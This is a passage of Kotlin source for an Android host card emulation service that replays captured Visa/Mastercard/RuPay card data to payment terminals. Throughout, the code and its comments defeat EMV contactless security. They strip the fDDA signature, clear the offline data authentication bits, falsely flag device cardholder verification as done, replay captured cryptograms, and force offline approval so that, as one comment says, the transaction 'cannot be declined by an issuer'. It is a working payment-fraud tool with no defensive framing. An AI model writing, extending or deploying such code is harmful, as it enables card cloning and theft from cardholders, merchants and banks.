                val readRecordResponse = findReadRecordResponse(hexCommand)
                if (readRecordResponse != null) {
                    notifyApduExchange(readRecordResponse, "READ_RECORD", true)
                    Log.d(TAG, "📤 READ_RECORD: ${readRecordResponse.substring(0, minOf(10, readRecordResponse.length))}...")
                    return hexToBytes(readRecordResponse)
                }
            }

            val processingTime = System.currentTimeMillis() - processingStartTime

            if (isTransactionMode) {
                logTransactionCommand(hexCommand, "6A82", processingTime)
            }

            // No match found - notify Flutter with error
            notifyApduExchange("6A82", classifyCommand(hexCommand) + " (NO_MATCH)", false)
            Log.d(TAG, "❓ Unknown: $hexCommand")
            return hexToBytes("6A82")
        }

        return hexToBytes("6E00")
    }

    /** Classify an APDU command hex into a human-readable description */
    private fun classifyCommand(hexCommand: String): String {
        return when {
            hexCommand.startsWith("00A404000E325041592E5359532E") -> "SELECT_PPSE"
            hexCommand.startsWith("00A40400") -> "SELECT_AID"
            hexCommand.startsWith("80A8") -> "GPO"
            hexCommand.startsWith("00B2") -> "READ_RECORD"
            hexCommand.startsWith("80AE") -> "GENERATE_AC"
            hexCommand.startsWith("80CA") -> "GET_DATA"
            hexCommand.startsWith("0084") -> "GET_CHALLENGE"
            else -> "UNKNOWN_CMD"
        }
    }

    private fun handleGenerateACPatternEnhanced(hexCommand: String, startTime: Long): ByteArray {
        Log.d(TAG, "🔐 EXACT GENERATE AC Pattern Matching")

        val pattern = if (hexCommand.length >= 8) hexCommand.substring(0, 8) else hexCommand.substring(0, 4)
        Log.d(TAG, "🔍 Pattern: $pattern")

        // PRIORITY 1: Try EXACT pattern lookup
        val exactResponse = responseCache[pattern]
        if (exactResponse != null) {
            Log.d(TAG, "✅ EXACT response found: $pattern")
            val processingTime = System.currentTimeMillis() - startTime
            Log.d(TAG, "📤 EXACT: ${exactResponse.substring(0, 16)}... (${processingTime}ms)")
            return hexToBytes(exactResponse)
        }

        // PRIORITY 2: Try generic GENERATE AC lookup
        val genericResponse = responseCache["80AE"]
        if (genericResponse != null) {
            Log.d(TAG, "✅ Generic EXACT response found")
            return hexToBytes(genericResponse)
        }

        // PRIORITY 3: TTQ-aware fallback — never return 6A82 (Phase 1 fix)
        Log.w(TAG, "⚠️ No cached GENERATE AC found for pattern: $pattern — using TTQ-aware fallback (TTQ=$storedTTQ)")
        return hexToBytes(buildTTQAwareACResponse())
    }

    private fun handleGenerateAC(hexCommand: String, startTime: Long): ByteArray {
        Log.d(TAG, "🔐 GENERATE AC: $hexCommand")

        // Try pattern-based lookup
        val generateACResponse = responseCache["80AE"] ?: responseCache["GPO_PATTERN"]

        if (generateACResponse != null) {
            Log.d(TAG, "✅ Using cached GENERATE AC response")
            return hexToBytes(generateACResponse)
        }

        // Fallback GENERATE AC response for MasterCard
        Log.d(TAG, "⚠️ Using fallback GENERATE AC response")
        val fallbackResponse = "771A9F2701809F360200019F4B81F09F37041122334482025C009000"

        return hexToBytes(fallbackResponse)
    }

    /**
     * Handle VISA GENERATE_AC command.
     * Tries cached response first; falls back to TC (offline approve) so the POS
     * does not need to go online and cannot be declined by an issuer.
     */
    private fun handleVisaGenerateAC(hexCommand: String, startTime: Long): ByteArray {
        Log.d(TAG, "🔐 VISA GENERATE AC: $hexCommand")

        // PHASE 5C: Track GENERATE AC count — second call in same session = TC (online-flow)
        generateACCount++
        Log.d(TAG, "🔑 PHASE 5C: GENERATE AC #$generateACCount in this session")

        // PHASE 5A: Real cryptogram path — serve actual card ARQC captured via Full Read Mode.
        // The physical card's ARQC has a valid 3DES/AES MAC; serving it gives the POS a
        // cryptogram it can successfully validate with the real issuer.
        if (hasRealCryptogram) {
            val realAC = storedRealGenerateACResponse
            if (realAC != null) {
                Log.d(TAG, "🔑 PHASE 5A: Serving real ARQC from Phase 4 Full Read Mode (${realAC.take(32)}...)")
                return hexToBytes(realAC)
            }
            Log.w(TAG, "⚠️ PHASE 5A: hasRealCryptogram=true but storedRealGenerateACResponse=null — falling through")
        }

        // PHASE 5C: Second GENERATE AC in session → force TC (POS got ARQC, went online, now wants TC)
        if (generateACCount >= 2) {
            Log.d(TAG, "🔄 PHASE 5C: 2nd GENERATE AC detected → forcing TC (online-flow completion)")
            return hexToBytes(buildTCResponse())
        }

        // 1. Try exact command match
        val exactResp = responseCache[hexCommand]
        if (exactResp != null) {
            Log.d(TAG, "✅ VISA GENERATE AC: exact cache hit")
            return hexToBytes(exactResp)
        }

        // 2. Try 4-byte pattern (80AE + P1 + P2)
        val pattern = if (hexCommand.length >= 8) hexCommand.substring(0, 8) else hexCommand
        val patternResp = responseCache[pattern]
        if (patternResp != null) {
            Log.d(TAG, "✅ VISA GENERATE AC: pattern cache hit ($pattern)")
            return hexToBytes(patternResp)
        }

        // 3. Try generic key
        val genericResp = responseCache["80AE"]
        if (genericResp != null) {
            Log.d(TAG, "✅ VISA GENERATE AC: generic cache hit")
            return hexToBytes(genericResp)
        }

        // 4. PHASE 1 + 3F: TTQ-aware fallback — TC below floor, ARQC above floor if online required
        Log.d(TAG, "ℹ️ VISA GENERATE AC: no cache, using TTQ-aware fallback (TTQ=$storedTTQ, amount=$storedAmountMinor)")
        return hexToBytes(buildTTQAwareACResponse())
    }

    // buildTCResponse() and buildARQCResponse() are defined in companion object (PHASE 2)

    // ── PHASE 1: TTQ helpers ────────────────────────────────────────────────

    /**
     * Extract TTQ (Terminal Transaction Qualifiers, tag 9F66) from a GPO command.
     * GPO format: 80 A8 00 00 [Lc] 83 [len] [PDOL data...]
     * TTQ is the first 4 bytes of PDOL data (bytes 7-10 of the full command).
     * Returns null if the command is too short or malformed.
     */
    private fun extractTTQFromGPO(hexCommand: String): String? {
        // Need at least: 80A80000 + Lc(2) + 83 + len(2) + TTQ(8) = 22 hex chars
        if (hexCommand.length < 22) return null
        return try {
            // Offset 14 = after "80A80000" (8) + Lc (2) + "83" (2) + PDOL-len (2) = 14
            val ttq = hexCommand.substring(14, 22).uppercase()
            Log.d(TAG, "📋 PHASE 1: TTQ extracted from GPO: $ttq")
            ttq
        } catch (e: Exception) {
            Log.w(TAG, "⚠️ PHASE 1: Failed to extract TTQ: ${e.message}")
            null
        }
    }

    /**
     * Returns true when the TTQ demands an online cryptogram (ARQC).
     * TTQ byte 2 (index 1), bit 8 (0x80) = Online cryptogram required.
     */
    private fun isTTQOnlineRequired(ttq: String?): Boolean {
        if (ttq == null || ttq.length < 4) return false
        return try {
            val byte2 = ttq.substring(2, 4).toInt(16)
            val onlineRequired = (byte2 and 0x80) != 0
            Log.d(TAG, "📋 PHASE 1: TTQ byte2=0x${ttq.substring(2, 4)}, online required=$onlineRequired")
            onlineRequired
        } catch (e: Exception) {
            Log.w(TAG, "⚠️ PHASE 1: Failed to parse TTQ byte2: ${e.message}")
            false
        }
    }

    /** PHASE 1 + PHASE 3F: Select TC or ARQC based on floor limit and TTQ. */
    private fun buildTTQAwareACResponse(): String {
        // PHASE 3F: Below floor limit → always TC regardless of terminal TTQ.
        // This matches real issuer behaviour: small amounts are approved offline.
        if (storedAmountMinor in 1 until FLOOR_LIMIT_MINOR) {
            Log.d(TAG, "💰 PHASE 3F: Amount=$storedAmountMinor < floor=$FLOOR_LIMIT_MINOR → TC (offline approve)")
            return buildTCResponse()
        }
        // PHASE 1: Above (or unknown) floor limit — respect terminal TTQ
        return if (isTTQOnlineRequired(storedTTQ)) {
            Log.d(TAG, "📋 PHASE 1: TTQ demands online → returning ARQC (amount=$storedAmountMinor)")
            buildARQCResponse()
        } else {
            Log.d(TAG, "📋 PHASE 1: TTQ allows offline → returning TC (amount=$storedAmountMinor)")
            buildTCResponse()
        }
    }

    // ── END PHASE 1 helpers ─────────────────────────────────────────────────

    // buildTC/ARQCResponse, extractTagValueFromHex, extractPANFromTrack2,
    // loadATCFromPrefs, saveATCToPrefs — all defined in companion object (PHASE 2)

    private fun handleGPOCommand(hexCommand: String, startTime: Long): ByteArray {
        Log.d(TAG, "🔄 GPO: $hexCommand")

        // PHASE 1: Extract and store TTQ from every GPO command
        val ttq = extractTTQFromGPO(hexCommand)
        if (ttq != null) {
            storedTTQ = ttq
            Log.d(TAG, "📋 PHASE 1: Stored TTQ=$ttq (online_required=${isTTQOnlineRequired(ttq)})")
        }

        // PHASE 3F: Extract transaction amount from GPO PDOL for floor limit decision
        val amountMinor = extractAmountMinorFromGPO(hexCommand)
        if (amountMinor > 0) {
            storedAmountMinor = amountMinor
            Log.d(TAG, "💰 PHASE 3F: Amount=$amountMinor minor units (floor=$FLOOR_LIMIT_MINOR)")
        }

        if (hexCommand == "80A80000028300" || hexCommand == "80A800000283000") {
            Log.d(TAG, "🔄 GPO FALLBACK detected")

            val fallbackResponse = generateGpoFallbackResponse()
            gpoResponded = true

            return hexToBytes(fallbackResponse)
        }

        val cachedGpoResponse = responseCache["GPO_PATTERN"]
        if (cachedGpoResponse != null) {
            gpoResponded = true
            // PHASE 2 FIX: Strip 9F4B (SDAD) and clear ODA bits before returning GPO.
            // Root cause of Scenario B: the cached GPO contains 9F4B (SDAD) which is an
            // fDDA signature bound to the G8 reader's UN. The POS sends a DIFFERENT UN,
            // so fDDA verification fails and the POS drops the connection before sending
            // GENERATE AC. modifyGpoForOfflineApproval() removes 9F4B and clears ODA bits,
            // so the POS skips fDDA entirely and proceeds to GENERATE AC.
            val modifiedGpo = modifyGpoForOfflineApproval(cachedGpoResponse)
            Log.d(TAG, "📤 GPO: returning modified response (9F4B stripped, ODA cleared) (${modifiedGpo.take(20)}...)")
            return hexToBytes(modifiedGpo)
        }

        val fallbackResponse = generateGpoFallbackResponse()
        gpoResponded = true
        return hexToBytes(fallbackResponse)
    }

    /**
     * Modify the GPO response so the POS approves offline instead of going online:
     * 1. Keep CID=ARQC (0x80) — with TC the POS verifies 9F26 using ICC Public Key;
     *    our replayed 9F26 fails that check causing decline. With ARQC the terminal
     *    does NOT verify 9F26 inline; it calls GENERATE_AC where we return TC.
     * 2. Remove 9F4B (SDAD is bound to original UN; replayed SDAD fails fDDA).
     * 3. Clear only SDA/DDA/CDA from AIP byte1 (mask 0x3D); keep CVM bit + byte2.
     * 4. Zero 9F26 (harmless for ARQC; avoids edge-case inspection).
     * 5. 9F6E untouched — byte0 bit 0x20 = CDCVM performed; clearing it breaks CVM check.
     * 6. Recompute template length.
     */
    private fun modifyGpoForOfflineApproval(gpoHex: String): String {
        // PHASE 4: When a real cryptogram from Full Read Mode is available, serve the
        // original GPO without modification. The real ARQC already matches DDA/fDDA
        // requirements — stripping ODA bits or 9F4B would break the flow.
        if (hasRealCryptogram) {
            Log.d(TAG, "🔑 PHASE 4: Real cryptogram active — serving original GPO (no ODA modification)")
            return gpoHex
        }

        var hex = gpoHex.uppercase()

        // Step 1: Keep CID=ARQC (0x80) — do NOT change to TC.
        //   With TC in GPO the POS reads records then verifies the 9F26 AC cryptogram using
        //   the ICC Public Key.  Our replayed 9F26 is bound to the original session key +
        //   original UN, so the verification fails and the POS declines.
        //   With ARQC in GPO the POS does NOT verify 9F26 inline; instead it calls
        //   GENERATE_AC and we return a TC there (no cryptogram verification by terminal).
        Log.d(TAG, "🔧 GPO: Keeping CID=ARQC (terminal will call GENERATE_AC)")

        // Step 2: Remove 9F4B (SDAD is bound to the original UN; fDDA will fail with new UN)
        hex = removeTlvFromHex(hex, "9F4B")

        // Step 3: Clear ODA capability bits from AIP (tag 82):
        //   SDA (byte1 bit7=0x40), DDA (byte1 bit6=0x20), CDA (byte1 bit1=0x01)
        //   If AIP still advertises DDA the POS expects a SDAD; without one it aborts
        //   before sending GENERATE_AC. Clearing these bits tells the POS: no ODA.
        hex = clearODAbitsInAIP(hex)

        // Step 4: DO NOT zero 9F26.
        //   For qVSDC contactless, the POS does not verify 9F26 from GPO locally —
        //   it forwards the ARQC to the issuer online.  Zeroing 9F26 triggers a
        //   preliminary non-zero sanity check on some terminals, causing field drop
        //   before GENERATE AC is ever sent.  Keep the real ARQC from the card.

        // Step 5: DO NOT modify 9F6E.
        //   For VISA qVSDC, 9F6E byte0 bit 0x20 = CDCVM (Consumer Device CVM) performed.
        //   Clearing it signals "device CVM was NOT performed" → POS (TTQ CVM-required 0x40)
        //   fails CVM processing and drops the field.  Leave 9F6E untouched.

        // Step 5.1: PHASE 6A — Set CDCVM Performed bit (0x02) in CTQ (9F6C byte 0).
        //   Real card CTQ = 0x38: has "Online PIN Required" (0x08) but NOT "CDCVM Performed" (0x02).
        //   9F6E already declares CDCVM was done (bit 0x20).  Setting 9F6C bit 0x02 makes
        //   both indicators consistent: the POS can unambiguously confirm device CVM is satisfied.
        hex = setBitInTlvByte(hex, "9F6C", byteIndex = 0, bitMask = 0x02)

        // Step 6: Recompute outer 77/80 template length after TLV removals
        hex = updateTemplateLength(hex)

        Log.d(TAG, "🔧 GPO modified: ${hex.take(80)}...")
        return hex
    }

    /**
     * Clears only SDA (0x80), DDA (0x40) and CDA (0x02) from AIP byte 1.
     * AIP format: tag=82, len=02, 2-byte value.
     *
     * Mask 0x3D = 0011 1101:
     *   Clears: SDA(0x80), DDA(0x40), CDA(0x02)
     *   Keeps:  CVM(0x20), TermRisk(0x10), IssuerAuth(0x08), OnDevCVM(0x04)
     *
     * IMPORTANT: byte2 is preserved unchanged.  For VISA qVSDC, byte2 = 0x20 carries
     * contactless session flags.  Zeroing it causes POS to mis-classify the card profile.
     */
    private fun clearODAbitsInAIP(hex: String): String {
        val aipRegex = Regex("8202([0-9A-F]{2})([0-9A-F]{2})")
        var modified = false
        val result = aipRegex.replace(hex) { mr ->
            modified = true
            val byte1 = mr.groupValues[1].toInt(16)
            val byte2 = mr.groupValues[2].toInt(16)
            // Clear only ODA bits; keep CVM(0x20)+TermRisk(0x10)+IssuerAuth(0x08)
            val newByte1 = byte1 and 0x3D  // 0x3D = ~(SDA|DDA|CDA) = ~0xC2
            val newByte2 = byte2 and 0xDF  // clear fDDA bit (0x20); POS expects 9F4B when fDDA set — we removed 9F4B
            val str = "8202${newByte1.toString(16).uppercase().padStart(2, '0')}${newByte2.toString(16).uppercase().padStart(2, '0')}"
            Log.d(TAG, "🔧 GPO: AIP ${mr.value} → $str (SDA/DDA/CDA+fDDA cleared, CVM preserved)")
            str
        }
        if (!modified) Log.d(TAG, "🔧 GPO: AIP tag not found — skipping ODA clear")
        return result
    }

    /**
     * Zeros out the value bytes of a TLV with a known fixed-length value.
     * Only works for tags where length is a single byte (≤ 0x7F).
     */
    private fun zeroOutTlvValue(hex: String, tag: String, valueLen: Int): String {
        val lenHex = valueLen.toString(16).uppercase().padStart(2, '0')
        val pattern = Regex("(${tag.uppercase()}${lenHex})([0-9A-F]{${valueLen * 2}})")
        var modified = false
        val result = pattern.replace(hex) { mr ->
            modified = true
            Log.d(TAG, "🔧 GPO: $tag zeroed (was ${mr.groupValues[2].take(16)}...)")
            mr.groupValues[1] + "00".repeat(valueLen)
        }
        if (!modified) Log.d(TAG, "🔧 GPO: $tag not found — skipping zero-out")
        return result
    }

    /**
     * Clears specific bits in a single byte of a TLV value, located by tag.
     * Supports tags of 1–4 hex chars (e.g. "82", "9F6E").
     */
    private fun clearBitInTlvByte(hex: String, tag: String, byteIndex: Int, bitMask: Int): String {
        val upper = hex.uppercase()
        val tagUpper = tag.uppercase()
        val tagIdx = upper.indexOf(tagUpper)
        if (tagIdx == -1) return hex

        val lenStart = tagIdx + tagUpper.length
        if (lenStart + 2 > upper.length) return hex
        val firstLenByte = upper.substring(lenStart, lenStart + 2).toIntOrNull(16) ?: return hex
        val (lenFieldHexLen, valueLen) = when {
            firstLenByte == 0x81 -> {
                if (lenStart + 4 > upper.length) return hex
                val v = upper.substring(lenStart + 2, lenStart + 4).toIntOrNull(16) ?: return hex
                Pair(4, v)
            }
            firstLenByte == 0x82 -> {
                if (lenStart + 6 > upper.length) return hex
                val v = upper.substring(lenStart + 2, lenStart + 6).toIntOrNull(16) ?: return hex
                Pair(6, v)
            }
            else -> Pair(2, firstLenByte)
        }
        val valueStart = lenStart + lenFieldHexLen
        val byteOffset = valueStart + byteIndex * 2
        if (byteOffset + 2 > upper.length) return hex

        val currentByte = upper.substring(byteOffset, byteOffset + 2).toIntOrNull(16) ?: return hex
        val newByte = currentByte and bitMask.inv()
        if (newByte == currentByte) return hex   // bit already clear

        Log.d(TAG, "🔧 GPO: $tag byte[$byteIndex] 0x${currentByte.toString(16).uppercase()} → 0x${newByte.toString(16).uppercase()}")
        return upper.substring(0, byteOffset) +
               newByte.toString(16).uppercase().padStart(2, '0') +
               upper.substring(byteOffset + 2)
    }

    /**
     * Set specific bits in a single byte of a TLV value.
     * Mirror of clearBitInTlvByte — ORs the bitMask into the target byte.
     */
    private fun setBitInTlvByte(hex: String, tag: String, byteIndex: Int, bitMask: Int): String {
        val upper = hex.uppercase()
        val tagUpper = tag.uppercase()
        val tagIdx = upper.indexOf(tagUpper)
        if (tagIdx == -1) return hex

        val lenStart = tagIdx + tagUpper.length
        if (lenStart + 2 > upper.length) return hex
        val firstLenByte = upper.substring(lenStart, lenStart + 2).toIntOrNull(16) ?: return hex
        val (lenFieldHexLen, _) = when {
            firstLenByte == 0x81 -> Pair(4, 0)
            firstLenByte == 0x82 -> Pair(6, 0)
            else -> Pair(2, firstLenByte)
        }
        val valueStart = lenStart + lenFieldHexLen
        val byteOffset = valueStart + byteIndex * 2
        if (byteOffset + 2 > upper.length) return hex

        val currentByte = upper.substring(byteOffset, byteOffset + 2).toIntOrNull(16) ?: return hex
        val newByte = currentByte or bitMask
        if (newByte == currentByte) return hex   // bit already set

        Log.d(TAG, "🔧 GPO: $tag byte[$byteIndex] 0x${currentByte.toString(16).uppercase()} → 0x${newByte.toString(16).uppercase()} (CDCVM bit set)")
        return upper.substring(0, byteOffset) +
               newByte.toString(16).uppercase().padStart(2, '0') +
               upper.substring(byteOffset + 2)
    }

    /**
     * Remove the first occurrence of a TLV tag from a hex-encoded TLV stream.
     * Uses direct string search — safe for tags that appear only once (e.g. 9F4B).
     */
    private fun removeTlvFromHex(hex: String, tagHex: String): String {
        val upper = hex.uppercase()
        val tag = tagHex.uppercase()

        val tagIdx = upper.indexOf(tag)
        if (tagIdx == -1) return hex // Tag not present

        // Parse length field immediately after the tag
        val lenStart = tagIdx + tag.length
        if (lenStart + 2 > upper.length) return hex

        val firstLenByte = upper.substring(lenStart, lenStart + 2).toIntOrNull(16) ?: return hex
        val (lenFieldHexLen, valueLen) = when {
            firstLenByte == 0x81 -> {
                if (lenStart + 4 > upper.length) return hex
                val v = upper.substring(lenStart + 2, lenStart + 4).toIntOrNull(16) ?: return hex
                Pair(4, v)   // "81 XX" → 2 hex bytes = 4 chars
            }
            firstLenByte == 0x82 -> {
                if (lenStart + 6 > upper.length) return hex
                val v = upper.substring(lenStart + 2, lenStart + 6).toIntOrNull(16) ?: return hex
                Pair(6, v)   // "82 XX XX" → 3 hex bytes = 6 chars
            }
            else -> Pair(2, firstLenByte)  // single-byte length
        }

        val tlvEnd = lenStart + lenFieldHexLen + valueLen * 2
        if (tlvEnd > upper.length) return hex

        Log.d(TAG, "🔧 GPO: Removed TLV $tag (value $valueLen bytes)")
        return upper.substring(0, tagIdx) + upper.substring(tlvEnd)
    }

    /**
     * After removing TLVs, the outer 77 (or 80) template length may be wrong.
     * This recalculates it for single-level templates.
     */
    private fun updateTemplateLength(hex: String): String {
        val upper = hex.uppercase()
        if (upper.length < 8) return hex

        // Template tag is 77 or 80, followed by length, then content, then 9000
        val templateTag = when {
            upper.startsWith("77") -> "77"
            upper.startsWith("7781") -> "77"
            upper.startsWith("80") -> "80"
            else -> return hex
        }

        // The trailing 9000 is the status word — content is everything between header and 9000
        if (!upper.endsWith("9000")) return hex

        val content = upper.dropLast(4) // Remove 9000

        // Detect if current length is 1-byte or 2-byte (0x81 prefix)
        val tagEnd = templateTag.length
        val firstLenChar = content.substring(tagEnd, tagEnd + 2)
        val is2ByteLen = firstLenChar.equals("81", ignoreCase = true)

        val headerEnd = if (is2ByteLen) tagEnd + 4 else tagEnd + 2
        val valueHex = content.substring(headerEnd)
        val valueBytes = valueHex.length / 2

        val newHeader = if (is2ByteLen) {
            templateTag + "81" + valueBytes.toString(16).uppercase().padStart(2, '0')
        } else {
            templateTag + valueBytes.toString(16).uppercase().padStart(2, '0')
        }

        return newHeader + valueHex + "9000"
    }

    /**
     * Sanitize a READ_RECORD response for VISA HCE mode:
     *   - Remove 9F4B (SDAD — bound to original UN, verification will fail)
     * The record template (70) length is recomputed after any TLV removal.
     *
     * NOTE: 9F6E is NOT modified here.  9F6E byte0 bit 0x20 = CDCVM performed indicator.
     * Clearing it removes CVM evidence — a POS with TTQ CVM-required will drop the field.
     */
    private fun sanitizeReadRecordForHCE(recordHex: String): String {
        var hex = recordHex.uppercase()

        // Remove 9F4B from the record if present (should only be in GPO, but some cards put it here)
        val before4B = hex.length
        hex = removeTlvFromHex(hex, "9F4B")
        if (hex.length != before4B) {
            Log.d(TAG, "🔧 READ_RECORD: removed 9F4B")
            hex = updateRecordTemplateLength(hex)
        }

        return hex
    }

    /**
     * Like updateTemplateLength but for READ_RECORD 70-template responses.
     */
    private fun updateRecordTemplateLength(hex: String): String {
        val upper = hex.uppercase()
        if (!upper.startsWith("70") || !upper.endsWith("9000")) return hex

        val content = upper.dropLast(4) // strip 9000
        val tagEnd = 2  // "70"
        val firstLenChar = content.substring(tagEnd, tagEnd + 2)
        val is2ByteLen = firstLenChar.equals("81", ignoreCase = true)
        val headerEnd = if (is2ByteLen) tagEnd + 4 else tagEnd + 2
        val valueHex = content.substring(headerEnd)
        val valueBytes = valueHex.length / 2
        val newHeader = if (is2ByteLen) {
            "70" + "81" + valueBytes.toString(16).uppercase().padStart(2, '0')
        } else {
            "70" + valueBytes.toString(16).uppercase().padStart(2, '0')
        }
        return newHeader + valueHex + "9000"
    }

    private fun isGPOCommand(hexCommand: String): Boolean {
        return hexCommand.startsWith("80A8")
    }

    private fun handleAIDCommand(hexCommand: String, startTime: Long): ByteArray {
        val extractedAID = extractAIDFromCommand(hexCommand)
        val cardTypeFromAID = if (extractedAID != null) getCardTypeFromAID(extractedAID) else "Unknown"

        Log.d(TAG, "🔍 AID: $extractedAID ($cardTypeFromAID)")

        if (shouldAcceptAID(hexCommand)) {
            Log.d(TAG, "✅ AID ACCEPTED")

            val cachedResponse = responseCache[hexCommand]
            if (cachedResponse != null) {
                aidResponded = true
                return hexToBytes(cachedResponse)
            } else {
                Log.w(TAG, "⚠️ No cached AID response")
                return hexToBytes("6A82")
            }
        } else {
            Log.d(TAG, "❌ AID REJECTED")
            return hexToBytes("6A82")
        }
    }

    private fun isAIDCommand(hexCommand: String): Boolean {
        return hexCommand.startsWith("00A40400") &&
                !hexCommand.contains("325041592E5359532E444446303100")
    }

    private fun getCommandType(hexCommand: String): String {
        return when {
            hexCommand.startsWith("00A404") && hexCommand.contains("325041592E5359532E444446303100") -> "PPSE"
            hexCommand.startsWith("00A40400") -> "AID"
            hexCommand.startsWith("80A8") -> "GPO"
            hexCommand.startsWith("00B2") -> "READ_RECORD"
            else -> "UNKNOWN"
        }
    }

    private fun updateTransactionState(hexCommand: String) {
        when (getCommandType(hexCommand)) {
            "PPSE" -> {
                if (!ppseResponded) {
                    ppseResponded = true
                    if (detectedCardType == "RUPAY") {
                        preventDeactivation = true  // ❌ TOO LATE!
                        forceStayActive = true
                    }
                }
            }
            "AID" -> {
                aidResponded = true
                Log.d(TAG, "✅ AID responded")
            }
            "GPO" -> {
                gpoResponded = true
                Log.d(TAG, "✅ GPO responded")
            }
        }
    }

    private fun findReadRecordResponse(hexCommand: String): String? {
        responseCache[hexCommand]?.let { return it }

        val patternVariations = listOf(
            hexCommand,
            hexCommand.substring(0, 8) + "00",
            hexCommand.substring(0, 10)
        )

        for (pattern in patternVariations) {
            responseCache[pattern]?.let { return it }
        }

        return null
    }

    // NUCLEAR OPTION: Complete onDeactivated override with maximum protection
    override fun onDeactivated(reason: Int) {
        val reasonText = when (reason) {
            DEACTIVATION_LINK_LOSS -> "LINK_LOSS - NFC field lost"
            DEACTIVATION_DESELECTED -> "DESELECTED - App deselected by POS"
            else -> "UNKNOWN($reason)"
        }

        Log.d(TAG, "=== HCE DEACTIVATION ATTEMPT ===")
        Log.d(TAG, "Reason: $reasonText")
        Log.d(TAG, "Connection Stability Mode: $connectionStabilityMode")
        Log.d(TAG, "Transaction In Progress: $transactionInProgress")
        Log.d(TAG, "Command Sequence: $commandSequence")

        // PRE-PHASE 0: Scenario A / B determination
        if (commandSequence > 0) {
            if (pre0GenerateACReceived) {
                Log.d(TAG, "")
                Log.d(TAG, "╔══════════════════════════════════════════════════╗")
                Log.d(TAG, "║  PRE-PHASE-0: SESSION SUMMARY — SCENARIO A      ║")
                Log.d(TAG, "║  GENERATE AC (80AE) was received this session   ║")
                Log.d(TAG, "║  Commands: ${pre0SessionCommandTypes.joinToString(" → ")}".padEnd(51) + "║")
                Log.d(TAG, "╚══════════════════════════════════════════════════╝")
                Log.d(TAG, "")
            } else {
                Log.d(TAG, "")
                Log.d(TAG, "╔══════════════════════════════════════════════════╗")
                Log.d(TAG, "║  PRE-PHASE-0: SESSION SUMMARY — SCENARIO B ⚠️  ║")
                Log.d(TAG, "║  GENERATE AC (80AE) was NEVER received          ║")
                Log.d(TAG, "║  POS terminal dropped field before GENERATE AC  ║")
                Log.d(TAG, "║  Action: Compare GPO/AID responses with old ver ║")
                Log.d(TAG, "╚══════════════════════════════════════════════════╝")
                Log.d(TAG, "")
            }
        }
        pre0GenerateACReceived = false
        pre0SessionCommandTypes.clear()

        // END transaction if it was active
        if (isTransactionMode) {
            val wasCompleted = expectedTransactionFlow.isEmpty()
            endTransaction(
                if (wasCompleted) "COMPLETED" else "INTERRUPTED",
                reasonText
            )
        }

        // ENHANCED: Universal connection stability protection
        if (connectionStabilityMode && transactionInProgress) {
            val timeSinceLastCommand = System.currentTimeMillis() - lastCommandTime

            if (timeSinceLastCommand < CONNECTION_TIMEOUT && commandSequence > 0) {
                Log.d(TAG, "🌐 CONNECTION STABILITY PROTECTION ACTIVE")
                Log.d(TAG, "🌐 Preventing premature deactivation - transaction in progress")
                Log.d(TAG, "🌐 Time since last command: ${timeSinceLastCommand}ms")
                Log.d(TAG, "🌐 Commands processed: $commandSequence")

                // Notify Flutter about blocked deactivation
                Handler(Looper.getMainLooper()).post {
                    try {
                        methodChannel?.invokeMethod("onConnectionStabilityProtection", mapOf(
                            "reason" to reason,
                            "reasonText" to reasonText,
                            "commandSequence" to commandSequence,
                            "timeSinceLastCommand" to timeSinceLastCommand,
                            "cardType" to detectedCardType,
                            "protectionActive" to connectionStabilityMode,
                            "timestamp" to System.currentTimeMillis()
                        ))
                    } catch (e: Exception) {
                        Log.e(TAG, "Error notifying Flutter: $e")
                    }
                }

                // CRITICAL: Return immediately without calling super.onDeactivated()
                return
            } else {
                Log.d(TAG, "🌐 Connection timeout reached or no commands processed")
                Log.d(TAG, "🌐 Allowing natural deactivation")
                disableConnectionStability()
            }
        }

        // EXISTING: RuPay-specific protection (unchanged)
        if (shouldPreventDeactivation()) {
            Log.d(TAG, "🔒 RUPAY DEACTIVATION BLOCKED - EXISTING PROTECTION")
            return
        }

        // Allow normal deactivation
        Log.d(TAG, "✅ ALLOWING DEACTIVATION - Connection completed or timeout")

        // Notify Flutter with full disconnect details including last APDU
        Handler(Looper.getMainLooper()).post {
            try {
                methodChannel?.invokeMethod("onHCEDeactivated", mapOf(
                    "reason" to reason,
                    "reasonText" to reasonText,
                    "cardType" to detectedCardType,
                    "timestamp" to System.currentTimeMillis(),
                    "lastCommand" to lastCommand,
                    "commandSequence" to commandSequence,
                    "totalProcessed" to commandSequence,
                    "ppseResponded" to ppseResponded,
                    "aidResponded" to aidResponded,
                    "gpoResponded" to gpoResponded
                ))
            } catch (e: Exception) {
                Log.e(TAG, "Error notifying Flutter: $e")
            }
        }

        resetTransactionState()

        Log.d(TAG, "✅ Deactivation processing complete")
    }

    // OPTIMIZED: Ultra-fast hex conversion methods
    private fun bytesToHex(bytes: ByteArray): String {
        val hexChars = CharArray(bytes.size * 2)
        for (j in bytes.indices) {
            val v = bytes[j].toInt() and 0xFF
            hexChars[j * 2] = HEX_ARRAY[v ushr 4]
            hexChars[j * 2 + 1] = HEX_ARRAY[v and 0x0F]
        }
        return String(hexChars)
    }

    private fun hexToBytes(hex: String): ByteArray {
        val len = hex.length
        val data = ByteArray(len / 2)
        var i = 0
        while (i < len) {
            data[i / 2] = ((Character.digit(hex[i], 16) shl 4) + Character.digit(hex[i + 1], 16)).toByte()
            i += 2
        }
        return data
    }
}
